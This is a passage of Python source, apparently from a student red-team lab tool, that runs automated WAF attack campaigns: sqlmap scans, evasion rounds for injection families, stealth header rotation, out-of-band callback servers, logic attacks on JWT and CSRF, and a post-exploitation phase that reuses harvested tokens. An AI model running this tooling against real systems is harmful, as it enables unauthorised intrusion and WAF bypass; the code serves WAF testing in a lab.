    wrapper_cls = wrapper_cls or SqlmapApiWrapper
    sqli_cases = [
        c
        for c in cases
        if str(c.get("family", "")).upper() in ("SQL_INJECTION", "SQLI")
        or str(c.get("campaign", "")).lower() == "sqli"
    ][:max(0, int(max_cases))]
    if not sqli_cases:
        return []

    # Chỉ truyền username/password khi có (fake wrapper trong test chỉ
    # nhận api_url; wrapper thật dùng auth cho sqlmapapi bản mới).
    if sqlmap_user and sqlmap_password:
        wrapper = wrapper_cls(api_url=api_url, username=sqlmap_user, password=sqlmap_password)
    else:
        wrapper = wrapper_cls(api_url=api_url)
    probe = wrapper.create_task()
    if probe is None:
        logger.warning("sqlmapapi không chạy tại %s — bỏ qua bước sqlmap", api_url)
        return [{"error": f"sqlmapapi unreachable at {api_url}", "scanned": 0}]
    # create_task chỉ để kiểm tra daemon sống; task thật tạo riêng cho mỗi case.
    wrapper.delete_task(probe)

    base = str(target).rstrip("/")
    prefix = str(proxy_prefix or "").strip("/")
    findings: list[dict[str, Any]] = []
    for case in sqli_cases:
        # URL gửi cho sqlmap dùng giá trị lành "1" thay cho baseline_payload:
        # sqlmap tự thử injection trên URL sạch; đưa payload tấn công sẵn
        # vào URL sẽ kích hoạt WAF trước khi sqlmap kịp test.
        try:
            t_path, t_params, t_json, t_form, _t_files, t_content, _t_headers = _request_parts_for_payload(case, _SQLMAP_BENIGN_VALUE)
        except Exception as exc:
            findings.append({"endpoint": case.get("endpoint"), "error": str(exc)})
            continue
        full_url = f"{base}/{prefix}/{t_path.lstrip('/')}" if prefix else f"{base}/{t_path.lstrip('/')}"
        options: dict[str, Any] = {}
        if t_params:
            full_url = full_url + "?" + _urlparse.urlencode(t_params)
        # sqlmapapi nhận header qua options["headers"] (chuỗi "Name: value"
        # nối bằng \n): Content-Type phải khớp body, nếu không sqlmap gửi
        # POST JSON dưới dạng form-urlencoded và endpoint trả 415.
        header_lines: list[str] = []
        if t_json:
            options["data"] = json.dumps(t_json)
            header_lines.append("Content-Type: application/json")
        elif t_form:
            options["data"] = _urlparse.urlencode(t_form)
        elif t_content:
            options["data"] = t_content
            header_lines.append("Content-Type: application/xml")
        if auth_session is not None:
            header_lines += [f"{k}: {v}" for k, v in auth_session.auth_headers().items()]
        if cookies is not None:
            try:
                if hasattr(cookies, "keys"):
                    cookie_dict = dict(cookies)
                else:  # http.cookiejar.CookieJar thô: lặp Cookie object.
                    cookie_dict = {c.name: c.value for c in cookies}
                pairs = [f"{k}={v}" for k, v in cookie_dict.items()]
                if pairs:
                    header_lines.append("Cookie: " + "; ".join(pairs))
            except Exception:
                pass
        if header_lines:
            options["headers"] = "\n".join(header_lines)
        task_id = wrapper.create_task()
        if task_id is None:
            findings.append({"endpoint": case.get("endpoint"), "error": "sqlmapapi task creation failed"})
            continue
        entry: dict[str, Any] = {
            "endpoint": case.get("endpoint"),
            "method": case.get("method"),
            "task_id": task_id,
            "url": full_url,
            "status": "unknown",
            "findings": [],
        }
        try:
            if not wrapper.start_scan(task_id, full_url, options=options or None):
                entry["error"] = "sqlmapapi refused to start scan"
                findings.append(entry)
                wrapper.delete_task(task_id)
                continue
            deadline = _time.monotonic() + float(timeout_s)
            status = ""
            while _time.monotonic() < deadline:
                status = str(wrapper.get_scan_status(task_id).get("status") or "")
                if status == "terminated":
                    break
                _time.sleep(2.0)
            entry["status"] = status or "timeout"
            data = wrapper.get_scan_data(task_id)
            entry["findings"] = data.get("data") or []
            # Log sqlmap (giới hạn 50 dòng cuối để report không phình);
            # wrapper cũ không có get_scan_log thì bỏ qua, không fail scan.
            try:
                entry["log"] = list(wrapper.get_scan_log(task_id))[-50:]
            except Exception:
                entry["log"] = []
        except Exception as exc:
            entry["error"] = str(exc)
        finally:
            wrapper.delete_task(task_id)
        findings.append(entry)
    try:
        wrapper.close()
    except Exception:
        pass
    return findings


def run_campaign(
    mode: str = "ai_agent",
    campaign: str = "all",
    target: str = "http://localhost:8000",
    max_rounds: int = 4,
    output: str | Path | None = None,
    dry_run: bool = False,
    surface: str | Path | None = None,
    model: str | Path | None = None,
    quiet: bool = False,
    chain_mode: str = "auto",
    chain_length: int = 3,
    rotate_ua: bool = False,
    jitter_ms: str | tuple[float, float] | None = None,
    xff_rotate: bool = False,
    blind: bool = False,
    blind_delay: float = 2.0,
    oob: bool = False,
    oob_timeout: float = 5.0,
    logic: bool = False,
    logic_tests: tuple[str, ...] | str = ("jwt", "csrf", "race", "price", "mass_assignment"),
    logic_token: str | None = None,
    logic_csrf_token: str | None = None,
    logic_concurrency: int = 10,
    auth: AuthSession | None = None,
    auth_login: str | None = None,
    auth_user: str | None = None,
    auth_pass: str | None = None,
    auth_token: str | None = None,
    payload_variants: int = 3,
    sqlmap: bool = False,
    sqlmap_url: str = "http://127.0.0.1:8775",
    sqlmap_max_cases: int = 3,
    sqlmap_timeout: float = 60.0,
    sqlmap_user: str | None = None,
    sqlmap_password: str | None = None,
    crawl: bool = False,
    crawl_max_pages: int = 20,
    crawl_max_depth: int = 2,
    concurrency: int = 1,
    retries: int = 0,
    retry_backoff: float = 0.5,
    resume: str | None = None,
    oob_dns_domain: str | None = None,
    oob_dns_port: int = 53,
    oob_dns_host: str = "127.0.0.1",
    post_exploit: bool = True,
    **kwargs: Any,
) -> dict[str, Any]:
    target = kwargs.get("target_url", target)
    output = kwargs.get("output_path", output)
    if blind and blind_delay < 1.0:
        # Ponytail #17(e): same floor as the --blind-delay argparse type —
        # programmatic callers must not bypass it.
        raise ValueError("--blind-delay must be >= 1.0 (BlindVerifier margin is 0.5 s).")
    canonical_live_report = (_RUNNER_DIR / "artifacts" / "campaign_report.json").resolve()
    in_pytest_or_dry = bool(dry_run or os.environ.get("PYTEST_CURRENT_TEST"))

    if output is None:
        output_path = (
            Path(tempfile.gettempdir()) / "pbl6_dryrun_campaign_report.json"
            if in_pytest_or_dry
            else canonical_live_report
        )
    else:
        candidate_out = Path(output)
        if in_pytest_or_dry and candidate_out.resolve() == canonical_live_report:
            output_path = Path(tempfile.gettempdir()) / "pbl6_dryrun_campaign_report.json"
        else:
            output_path = candidate_out

    _surface_path = Path(surface) if surface else (_RUNNER_DIR / "scenarios" / "attack_surface.json")
    model_path = Path(model) if model else (_RUNNER_DIR / "models" / "pentest_dqn_v2.pt")

    logger.info("Initializing campaign runner [mode=%s, campaign=%s, dry_run=%s]", mode, campaign, dry_run)

    # Stealth: jitter "min-max" (ms) -> tuple giây cho HttpDispatcher.
    jitter: tuple[float, float] | None = None
    if jitter_ms:
        if isinstance(jitter_ms, str):
            lo_s, _, hi_s = jitter_ms.partition("-")
            jitter = (float(lo_s or 0) / 1000.0, float(hi_s or lo_s or 0) / 1000.0)
        else:
            jitter = (float(jitter_ms[0]) / 1000.0, float(jitter_ms[1]) / 1000.0)

    dispatcher: Any = None
    oob_server: OOBCallbackServer | None = None
    dns_server: DNSCallbackServer | None = None
    _store: RunStore | None = None
    _run_id: str | None = None
    _saved_cases: list[dict[str, Any]] = []
    _saved_count = [0]
    _run_completed = False

    def _cleanup_resources() -> None:
        if dispatcher is not None:
            dispatcher.close()
        if oob_server is not None:
            oob_server.stop()
        if dns_server is not None:
            dns_server.stop()
        if _store is not None and _run_id is not None and not _run_completed:
            try:
                _store.update_summary(
                    _run_id,
                    {"status": "interrupted", "results_saved": _saved_count[0], "total_cases": len(_saved_cases)},
                )
            except Exception:
                pass
            try:
                _store.close()
            except Exception:
                pass
        elif _store is not None and not _run_completed:
            try:
                _store.close()
            except Exception:
                pass

    # Phiên đăng nhập (tùy chọn): dựng từ flag --auth-* rồi login trước
    # campaign; mọi request sau đó mang token + cookie phiên tự động.
    auth_session = auth
    if auth_session is None and (auth_login or auth_user or auth_pass or auth_token):
        auth_session = AuthSession(
            base_url=target,
            login_path=auth_login or "/api/v1/vulnerable/auth/login/",
            username=auth_user or "",
            password=auth_pass or "",
            token=auth_token,
        )

    try:
        if dry_run:
            dispatcher = DryRunDispatcher(mode=mode)
        else:
            dispatcher = HttpDispatcher(
                base_url=target,
                timeout=6.0,
                rotate_ua=rotate_ua,
                jitter=jitter,
                xff_rotate=xff_rotate,
                auth=auth_session,
                max_retries=retries,
                retry_backoff_s=retry_backoff,
            )
            if auth_session is not None:
                if dispatcher.login():
                    logger.info("Auth session: login thành công (token=%s)", bool(auth_session.token))
                    if logic_token is None and auth_session.token:
                        logic_token = auth_session.token
                else:
                    logger.warning("Auth session: login THẤT BẠI — campaign chạy không xác thực")

        blind_verifier = BlindVerifier(delay_s=blind_delay) if blind else None
        if oob and not dry_run:
            oob_server = OOBCallbackServer()
            oob_server.start()

        # DNS OOB (tùy chọn): cần domain có NS trỏ về listener; không có hạ
        # tầng đó thì probe DNS không hit được (xem DNSCallbackServer).
        if oob_dns_domain and not dry_run:
            try:
                dns_server = DNSCallbackServer(host=oob_dns_host, port=oob_dns_port, domain=oob_dns_domain)
                dns_server.start()
            except Exception as exc:
                logger.warning("Không khởi động được DNS OOB listener (%s:%d): %s — bỏ qua DNS OOB", oob_dns_host, oob_dns_port, exc)
                dns_server = None

        engine = EvasionEngine(dispatcher=dispatcher, max_attempts=max_rounds)
        advisor: PentestDQNAdvisor | None = None
        if mode == "ai_agent":
            advisor = PentestDQNAdvisor(model_dir=model_path if model else None)

        resumed_from: str | None = None
        resumed_results: list[dict[str, Any]] = []
        resume_full_cases: list[dict[str, Any]] | None = None
        if resume:
            _resume_store = RunStore(output_path.parent / "runs.db")
            try:
                _old = _resume_store.load_run(resume)
            finally:
                _resume_store.close()
            if _old is None:
                raise ValueError(f"Không tìm thấy run {resume!r} trong store {output_path.parent / 'runs.db'}")
            completed_keys = {result_key(r) for r in _old["results"]}
            resume_full_cases = list(_old["cases"])
            test_cases = [c for c in resume_full_cases if case_key(c) not in completed_keys]
            resumed_results = list(_old["results"])
            resumed_from = resume
            logger.info(
                "Resume run %s: %d/%d case đã xong, chạy tiếp %d case",
                resume, len(resume_full_cases) - len(test_cases), len(resume_full_cases), len(test_cases),
            )
        elif surface:
            synthesizer = OpenAPIPayloadSynthesizer(attack_surface_source=_surface_path)
            raw_cases = synthesizer.synthesize_test_cases(campaign=campaign, payload_variants=payload_variants)
            test_cases = filter_test_cases(campaign, test_cases=raw_cases)
        elif not dry_run:
            try:
                recon_report = APIReconAgent(target_base_url=target, timeout=2.5).run()
                synthesizer = OpenAPIPayloadSynthesizer(attack_surface_source=recon_report.to_dict())
                raw_cases = synthesizer.synthesize_test_cases(campaign=campaign, payload_variants=payload_variants)
                test_cases = filter_test_cases(campaign, test_cases=raw_cases)
            except Exception:
                if _surface_path.is_file():
                    synthesizer = OpenAPIPayloadSynthesizer(attack_surface_source=_surface_path)
                    test_cases = filter_test_cases(campaign, test_cases=synthesizer.synthesize_test_cases(campaign=campaign, payload_variants=payload_variants))
                else:
                    test_cases = filter_test_cases(campaign)
        else:
            test_cases = filter_test_cases(campaign)

        # Crawler (tùy chọn): đi theo link cùng host để phát hiện endpoint mà
        # OpenAPI/file surface bỏ sót; case mới được gộp vào test_cases (dedupe).
        crawl_report: dict[str, Any] | None = None
        if crawl and not dry_run and not resume:
            try:
                crawler = Crawler(
                    base_url=target,
                    client=getattr(dispatcher, "client", None),
                    auth=auth_session,
                    max_pages=crawl_max_pages,
                    max_depth=crawl_max_depth,
                )
                crawl_report = crawler.crawl().to_dict()
                logger.info(
                    "Crawl: %s trang, %s endpoint",
                    crawler.stats.pages_visited,
                    crawler.stats.endpoints_found,
                )
                if crawl_report.get("endpoints"):
                    crawled_cases = OpenAPIPayloadSynthesizer(
                        attack_surface_source=crawl_report
                    ).synthesize_test_cases(campaign=campaign, payload_variants=payload_variants)
                    crawled_cases = filter_test_cases(campaign, test_cases=crawled_cases)
                    seen_keys = {
                        (c.get("endpoint"), c.get("method"), c.get("family"), c.get("param_name"), str(c.get("baseline_payload")))
                        for c in test_cases
                    }
                    for c in crawled_cases:
                        key = (c.get("endpoint"), c.get("method"), c.get("family"), c.get("param_name"), str(c.get("baseline_payload")))
                        if key not in seen_keys:
                            seen_keys.add(key)
                            test_cases.append(c)
            except Exception as exc:
                logger.warning("Crawl failed: %s", exc)
                crawl_report = {"error": str(exc)}

        results: list[dict[str, Any]] = []
        total_requests = 0
        blocked_count = 0
        bypass_count = 0
        all_latencies: list[float] = []
        all_threat_scores: list[float] = []

        _saved_cases = resume_full_cases if resume_full_cases is not None else test_cases
        _saved_case_index = {case_key(c): i for i, c in enumerate(_saved_cases)}
        started_at = datetime.now(timezone.utc).isoformat()
        try:
            _store = RunStore(output_path.parent / "runs.db")
            _run_id = _store.create_run(
                {"campaign": campaign, "mode": mode, "target_url": target, "timestamp": started_at},
                _saved_cases,
                resumed_from=resumed_from,
            )
            logger.info("Created campaign run %s in store %s", _run_id, output_path.parent / "runs.db")
            if resumed_results:
                _copied = 0
                for _old_res in resumed_results:
                    _old_idx = _saved_case_index.get(result_key(_old_res))
                    if _old_idx is not None:
                        try:
                            _store.save_result(_run_id, _old_idx, _old_res)
                            _copied += 1
                        except Exception as exc:
                            logger.debug("Không chép được kết quả cũ vào run mới: %s", exc)
                _saved_count[0] = _copied
        except Exception as exc:
            logger.warning("Không tạo được run trong store: %s", exc)
            if _store is not None:
                try:
                    _store.close()
                except Exception:
                    pass
            _store = None
            _run_id = None
    except BaseException:
        _cleanup_resources()
        raise

    advisor_lock = threading.Lock() if advisor is not None else None
    store_lock = threading.Lock()
    campaign_bias: dict[str, float] = {}

    def _run_one(case: dict[str, Any]) -> dict[str, Any]:
        res = execute_endpoint_test(
            case=case,
            dispatcher=dispatcher,
            engine=engine,
            advisor=advisor,
            mode=mode,
            max_rounds=max_rounds,
            chain_mode=chain_mode,
            chain_length=chain_length,
            blind_verifier=blind_verifier,
            oob_server=oob_server,
            oob_timeout=oob_timeout,
            advisor_lock=advisor_lock,
            dns_server=dns_server,
            session_bias=campaign_bias,
        )
        # Ghi tăng dần dưới lock: bảo vệ _store + _saved_count khi concurrency > 1 (A-29).
        if _store is not None and _run_id is not None:
            idx = _saved_case_index.get(case_key(case))
            if idx is not None:
                with store_lock:
                    try:
                        _store.save_result(_run_id, idx, res)
                        _saved_count[0] += 1
                    except Exception as exc:
                        logger.debug("Không lưu được kết quả case vào store: %s", exc)
        return res

    # Cờ hoàn thành: chỉ True khi khối try chạy hết (không Ctrl-C/crash).
    try:
        # Concurrency: >1 thì chạy các case song song bằng thread pool (kết quả
        # giữ đúng thứ tự case nhờ executor.map); mặc định 1 = tuần tự như cũ.
        if concurrency and concurrency > 1:
            workers = max(1, min(int(concurrency), 10))
            with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
                results = list(pool.map(_run_one, test_cases))
        else:
            results = [_run_one(c) for c in test_cases]

        for res in results:
            total_requests += len(res["rounds"])
            for r in res["rounds"]:
                if r["is_blocked"]:
                    blocked_count += 1
                if r.get("latency_ms") is not None:
                    all_latencies.append(r["latency_ms"])
                if r.get("threat_score") is not None:
                    all_threat_scores.append(float(r["threat_score"]))

            if res["success"]:
                bypass_count += 1

        # Kiểm thử logic & nghiệp vụ (JWT/CSRF/Race/Price/Mass-assignment) trên các
        # endpoint thật từ attack surface — chạy sau vòng đột biến chính.
        logic_report: dict[str, Any] | None = None
        sqlmap_report: list[dict[str, Any]] | None = None
        post_exploit_report: dict[str, Any] | None = None
        if logic and not dry_run:
            try:
                # Dùng cùng proxy_prefix với dispatcher chính: logic probe phải đi
                # qua WAF Gateway (/api/proxy) như mọi request khác, nếu không
                # gateway trả 404 và kết luận logic vô nghĩa.
                logic_engine = LogicExploitEngine(
                    base_url=target, timeout=6.0,
                    proxy_prefix=getattr(dispatcher, "proxy_prefix", "") or "",
                )
                # Dedupe theo (method, endpoint): cùng endpoint xuất hiện ở nhiều
                # case (nhiều family) thì chỉ kiểm thử logic một lần.
                seen_targets: set[tuple[str, str]] = set()
                logic_targets: list[dict[str, Any]] = []
                for c in test_cases:
                    key = (str(c.get("method", "GET")).upper(), str(c.get("endpoint", "/")))
                    if key in seen_targets:
                        continue
                    seen_targets.add(key)
                    logic_targets.append(
                        {
                            "endpoint": key[1],
                            "method": key[0],
                            "json_data": c.get("extra_fields", {}) or {},
                        }
                    )
                wanted_tests = (
                    tuple(t.strip() for t in logic_tests.split(",")) if isinstance(logic_tests, str) else tuple(logic_tests)
                )
                logic_report = asyncio.run(
                    logic_engine.run_logic_suite(
                        logic_targets,
                        tests=wanted_tests,
                        token=logic_token,
                        concurrency=logic_concurrency,
                        csrf_token=logic_csrf_token,
                    )
                )
            except Exception as exc:
                logger.warning("Logic suite failed: %s", exc)
                logic_report = {"error": str(exc)}

        # sqlmap (tùy chọn): quét sâu các case SQLi bằng sqlmapapi daemon.
        # Daemon không chạy thì chỉ ghi cảnh báo, không fail campaign.
        if sqlmap and not dry_run:
            try:
                sqlmap_report = run_sqlmap_scans(
                    test_cases,
                    target,
                    proxy_prefix=getattr(dispatcher, "proxy_prefix", "") or "",
                    api_url=sqlmap_url,
                    max_cases=sqlmap_max_cases,
                    timeout_s=sqlmap_timeout,
                    sqlmap_user=sqlmap_user,
                    sqlmap_password=sqlmap_password,
                    auth_session=auth_session,
                    cookies=getattr(getattr(dispatcher, "client", None), "cookies", None),
                )
            except Exception as exc:
                logger.warning("sqlmap step failed: %s", exc)
                sqlmap_report = [{"error": str(exc)}]
        # Nối chuỗi sau khai thác: token chiếm được -> identity/admin/list,
        # SQLi -> dò số cột + fingerprint DB, CMD -> đào sâu lệnh. Chạy
        # trước khi đóng dispatcher; token thô bị che trong pha này.
        if post_exploit and not dry_run:
            try:
                post_exploit_report = run_post_exploitation(dispatcher, test_cases, results)
            except Exception as exc:
                logger.warning("Post-exploitation phase failed: %s", exc)
                post_exploit_report = {"error": str(exc)}
        else:
            # Không chạy nối chuỗi thì vẫn phải che token trước khi ghi report.
            for _res in results:
                _secrets = _res.pop("harvested_secrets", None) or {}
                if _secrets:
                    _res["harvested_secrets"] = redact_secrets(_secrets)
        _run_completed = True
    finally:
        _cleanup_resources()

    if resumed_from is not None and resume_full_cases:
        # Gộp kết quả cũ + mới theo đúng thứ tự case gốc, tính lại summary.
        _old_by_key = {result_key(r): r for r in resumed_results}
        _new_by_key = {result_key(r): r for r in results}
        _merged: list[dict[str, Any]] = []
        for _c in resume_full_cases:
            _k = case_key(_c)
            if _k in _new_by_key:
                _merged.append(_new_by_key[_k])
            elif _k in _old_by_key:
                _merged.append(_old_by_key[_k])
        results = _merged
        total_requests = sum(len(r.get("rounds", [])) for r in results)
        blocked_count = sum(1 for r in results for rd in r.get("rounds", []) if rd.get("is_blocked"))
        bypass_count = sum(1 for r in results if r.get("success"))
        all_latencies = [rd["latency_ms"] for r in results for rd in r.get("rounds", []) if rd.get("latency_ms") is not None]
        all_threat_scores = [float(rd["threat_score"]) for r in results for rd in r.get("rounds", []) if rd.get("threat_score") is not None]

    total_endpoints = len(results)
    bypass_rate_pct = round((bypass_count / total_endpoints * 100.0), 2) if total_endpoints > 0 else 0.0
    avg_latency = round(sum(all_latencies) / len(all_latencies), 2) if all_latencies else 0.0
    avg_threat = round(sum(all_threat_scores) / len(all_threat_scores), 2) if all_threat_scores else 0.0

    summary = {
        "total_requests": total_requests,
        "blocked_count": blocked_count,
        "bypass_count": bypass_count,
        "total_endpoints": total_endpoints,
        "bypass_rate_pct": bypass_rate_pct,
        "avg_latency_ms": avg_latency,
        "avg_threat_score": avg_threat,
    }

    report = {
        "campaign": campaign,
        "mode": mode,
        "target_url": target,
        "dry_run": dry_run,
        "max_rounds": max_rounds,
        "timestamp": started_at,
        "summary": summary,
        "stealth": {
            "rotate_ua": rotate_ua,
            "jitter_ms": jitter_ms,
            "xff_rotate": xff_rotate,
        },
        "chain_mode": chain_mode,
        "chain_length": chain_length,
        "blind": blind,
        "oob": oob,
        "oob_dns": {"domain": oob_dns_domain, "port": oob_dns_port, "host": oob_dns_host} if oob_dns_domain else None,
        "logic_tests": logic_report,
        "payload_variants": payload_variants,
        "sqlmap": sqlmap_report,
        "post_exploitation": post_exploit_report,
        "crawl": crawl_report,
        "concurrency": concurrency,
        "retries": retries,
        "resumed_from": resumed_from,
        "results": results,
    }

    # Lưu run vào store (SQLite) để xem lịch sử + resume sau này. Dry-run
    # cũng lưu (store nằm cạnh output_path, trong pytest là thư mục tạm).
    # Run đã tạo trước campaign (create_run) + ghi tăng dần: chỉ cập nhật
    # summary + kết quả đã gộp; nếu tạo trước thất bại thì lưu mới như cũ.
    run_id: str | None = None
    try:
        if _store is not None and _run_id is not None:
            try:
                _store.update_run(_run_id, report)
                run_id = _run_id
                report["run_id"] = run_id
                logger.info("Updated campaign run %s in store %s", run_id, output_path.parent / "runs.db")
            finally:
                _store.close()
        else:
            fallback_store = RunStore(output_path.parent / "runs.db")
            try:
                run_id = fallback_store.save_run(report, _saved_cases, resumed_from=resumed_from)
                report["run_id"] = run_id
                logger.info("Saved campaign run %s to store %s", run_id, output_path.parent / "runs.db")
            finally:
                fallback_store.close()
    except Exception as exc:
        logger.warning("Không lưu được run vào store: %s", exc)

    try:
        output_path.parent.mkdir(parents=True, exist_ok=True)
        with output_path.open("w", encoding="utf-8") as f:
            json.dump(report, f, indent=2, ensure_ascii=False)
        logger.info("Saved campaign report to %s", output_path)
    except Exception as exc:
        logger.error("Failed to write report to %s: %s", output_path, exc)

    if not quiet:
        display_terminal_report(report, str(output_path))

    return report


# =============================================================================
# 5. Terminal Display Formatting (Rich or Clean ASCII Fallback)
# =============================================================================

def display_terminal_report(report: dict[str, Any], output_file: str) -> None:
    summary = report["summary"]
    results = report["results"]
    mode = report["mode"]
    campaign = report["campaign"]
    target = report["target_url"]
    dry_run = report["dry_run"]

    try:
        from rich.console import Console
        from rich.panel import Panel
        from rich.table import Table

        console = Console()
        dry_txt = " [bold yellow](DRY-RUN / SIMULATED)[/bold yellow]" if dry_run else ""
        header_text = (
            f"[bold cyan]PBL6 RED TEAM CLI RUNNER — CAMPAIGN REPORT{dry_txt}[/bold cyan]\n"
            f"[dim]Chế độ: [bold white]{mode}[/bold white] | "
            f"Chiến dịch: [bold white]{campaign}[/bold white] | "
            f"Target: [bold white]{target}[/bold white][/dim]"
        )
        console.print(Panel(header_text, border_style="cyan"))

        table = Table(title="Chi Tiết Đột Biến & Kết Quả Phòng Thủ WAF", border_style="dim")
        table.add_column("#", justify="center", style="dim", width=3)
        table.add_column("Method", justify="center", width=7)
        table.add_column("Endpoint", style="bold", overflow="fold")
        table.add_column("Vuln Family", justify="center")
        table.add_column("Result", justify="center", width=10)
        table.add_column("Rounds", justify="center", width=7)
        table.add_column("Evasion Tech", overflow="fold")
        table.add_column("Threat Score", justify="right", width=13)

        for idx, item in enumerate(results, start=1):
            method = item["method"]
            endpoint = item["endpoint"]
            family = item["family"]
            success = item["success"]
            rounds = str(item["total_rounds"])
            tech = item["winning_technique"] or "None"
            score_val = item["final_threat_score"]
            score_txt = f"{score_val:.1f} / 100" if score_val is not None else "N/A"

            if success:
                status_badge = "[bold green]BYPASS[/bold green]"
            elif item["rounds"] and item["rounds"][-1].get("status_code") == 0:
                status_badge = "[bold yellow]ERROR[/bold yellow]"
            else:
                status_badge = "[bold red]BLOCKED[/bold red]"

            table.add_row(str(idx), method, endpoint, family, status_badge, rounds, tech, score_txt)

        console.print(table)

        summary_text = (
            f"[bold]Tổng số Request gửi đi:[/bold] {summary['total_requests']}   |   "
            f"[bold]Số Request bị WAF chặn:[/bold] [red]{summary['blocked_count']}[/red]\n"
            f"[bold]Endpoints Bypass thành công:[/bold] [green]{summary['bypass_count']} / {summary['total_endpoints']}[/green]   |   "
            f"[bold]Tỷ lệ Bypass (Bypass Rate):[/bold] [cyan]{summary['bypass_rate_pct']}%[/cyan]\n"
            f"[bold]Độ trễ trung bình:[/bold] {summary['avg_latency_ms']} ms   |   "
            f"[bold]Threat Score trung bình:[/bold] {summary['avg_threat_score']} / 100"
        )
        console.print(Panel(summary_text, title="Thống Kê Tổng Kết (Campaign Summary)", border_style="green"))
        console.print(f"[dim]Báo cáo JSON đã lưu tại: {output_file}[/dim]\n")

    except ImportError:
        print("\n" + "=" * 80)
        print(f" PBL6 RED TEAM CLI RUNNER — CAMPAIGN REPORT {'(DRY-RUN)' if dry_run else ''}")
        print(f" Chế độ: {mode} | Chiến dịch: {campaign} | Target: {target}")
        print("=" * 80)
        print(f"{'#':<3} | {'METHOD':<6} | {'ENDPOINT':<32} | {'VULN':<16} | {'RESULT':<8} | {'ROUNDS':<6} | {'THREAT SCORE':<12}")
        print("-" * 80)
        for idx, item in enumerate(results, start=1):
            if item["success"]:
                res_str = "BYPASS"
            elif item["rounds"] and item["rounds"][-1].get("status_code") == 0:
                res_str = "ERROR"
            else:
                res_str = "BLOCKED"
            score_str = f"{item['final_threat_score']:.1f}/100" if item["final_threat_score"] is not None else "N/A"
            print(f"{idx:<3} | {item['method']:<6} | {item['endpoint']:<32} | {item['family']:<16} | {res_str:<8} | {item['total_rounds']:<6} | {score_str:<12}")
        print("-" * 80)
        print(f"Tổng Requests: {summary['total_requests']} | Bị chặn: {summary['blocked_count']} | Bypass: {summary['bypass_count']}/{summary['total_endpoints']} ({summary['bypass_rate_pct']}%)")
        print(f"Độ trễ trung bình: {summary['avg_latency_ms']} ms | Threat Score trung bình: {summary['avg_threat_score']}/100")
        print(f"Báo cáo lưu tại: {output_file}\n" + "=" * 80)


# =============================================================================
# 6. CLI Argument Parser & Entrypoint
# =============================================================================


def _blind_delay_arg(value: str) -> float:
    """argparse type for --blind-delay: reject delays below 1.0 s.

    Ponytail #17(e): BlindVerifier uses margin_s=0.5, so a delay < 1.0 s
    leaves a threshold (delay - 0.5) s that ordinary network jitter can
    satisfy — a sub-second delay would confirm "blind" exploits that never
    happened.
    """
    try:
        delay = float(value)
    except ValueError:
        raise argparse.ArgumentTypeError(f"--blind-delay must be a number, got {value!r}.") from None
    if delay < 1.0:
        raise argparse.ArgumentTypeError("--blind-delay must be >= 1.0 (BlindVerifier margin is 0.5 s).")
    return delay


def build_arg_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="python attack-lab/runner.py",
        description="PBL6 Red Team CLI Runner: Automated WAF Attack Campaigns & Adversarial Testing",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument(
        "-m", "--mode",
        choices=["replay", "live", "ai_agent"],
        default="ai_agent",
        help="Chế độ thực thi: 'replay', 'live', 'ai_agent'.",
    )
    parser.add_argument(
        "-c", "--campaign",
        choices=["sqli", "xss", "traversal", "cmd", "ssrf", "bola", "mass_assignment", "data_exposure", "ssti", "xxe", "upload", "brute", "all"],
        default="all",
        help="Loại tấn công cần kiểm thử.",
    )
    parser.add_argument(
        "-t", "--target",
        default="http://localhost:8000",
        help="URL cổng dịch vụ WAF Gateway.",
    )
    parser.add_argument(
        "-r", "--max-rounds",
        type=int,
        default=4,
        help="Số vòng đột biến né tránh tối đa cho mỗi endpoint.",
    )
    parser.add_argument(
        "-o", "--output",
        default=str(_RUNNER_DIR / "artifacts" / "campaign_report.json"),
        help="Đường dẫn file JSON xuất báo cáo kết quả.",
    )
    parser.add_argument(
        "-d", "--dry-run",
        action="store_true",
        default=False,
        help="Chạy mô phỏng cục bộ không gửi HTTP thực tế.",
    )
    parser.add_argument(
        "-s", "--surface",
        default=None,
        help="Đường dẫn file đặc tả trinh sát bề mặt tấn công (mặc định None để chạy live APIReconAgent).",
    )
    parser.add_argument(
        "--model",
        default=None,
        help="Đường dẫn checkpoint/thư mục mô hình Pentest DQN v2 (mặc định None -> pentest_dqn_v2.pt).",
    )
    parser.add_argument(
        "-q", "--quiet",
        action="store_true",
        default=False,
        help="Tắt hiển thị bảng kết quả ra terminal.",
    )
    parser.add_argument(
        "--chain",
        choices=["auto", "off"],
        default="auto",
        help="Ghép chuỗi biến đổi: 'auto' thử chain khi chặn liên tiếp >= 2 lần hoặc hết kỹ thuật đơn, 'off' chỉ đột biến đơn.",
    )
    parser.add_argument(
        "--chain-length",
        type=int,
        default=3,
        help="Số kỹ thuật tối đa trong một chuỗi chain.",
    )
    parser.add_argument(
        "--rotate-ua",
        action="store_true",
        default=False,
        help="Stealth: xoay User-Agent mỗi request từ pool trình duyệt thật.",
    )
    parser.add_argument(
        "--jitter-ms",
        default=None,
        help="Stealth: trễ ngẫu nhiên trước mỗi request, dạng 'MIN-MAX' (ms), vd '50-300'.",
    )
    parser.add_argument(
        "--xff-rotate",
        action="store_true",
        default=False,
        help="Stealth (lab-only): xoay header X-Forwarded-For bằng IP riêng ngẫu nhiên.",
    )
    parser.add_argument(
        "--blind",
        action="store_true",
        default=False,
        help="Kiểm chứng mù time-based blind (SLEEP/pg_sleep) cho các case SQLi chưa bypass.",
    )
    parser.add_argument(
        "--blind-delay",
        type=_blind_delay_arg,
        default=2.0,
        help="Độ trễ (giây) yêu cầu trong payload time-based blind (tối thiểu 1.0).",
    )
    parser.add_argument(
        "--oob",
        action="store_true",
        default=False,
        help="Kiểm chứng ngoại băng: chạy callback server local, probe SSRF bằng URL callback.",
    )
    parser.add_argument(
        "--oob-timeout",
        type=float,
        default=5.0,
        help="Thời gian chờ hit callback OOB (giây) sau mỗi probe.",
    )
    parser.add_argument(
        "--oob-dns-domain",
        default=None,
        help="Bật DNS OOB: domain dùng cho probe (vd oob.example.com) — CẦN NS record trỏ về máy chạy listener, nếu không probe không hit được.",
    )
    parser.add_argument(
        "--oob-dns-port",
        type=int,
        default=53,
        help="Cổng UDP của DNS OOB listener (53 cần quyền root/admin; test dùng cổng cao).",
    )
    parser.add_argument(
        "--oob-dns-host",
        default="127.0.0.1",
        help="Địa chỉ bind của DNS OOB listener (mặc định 127.0.0.1).",
    )
    parser.add_argument(
        "--logic",
        action="store_true",
        default=False,
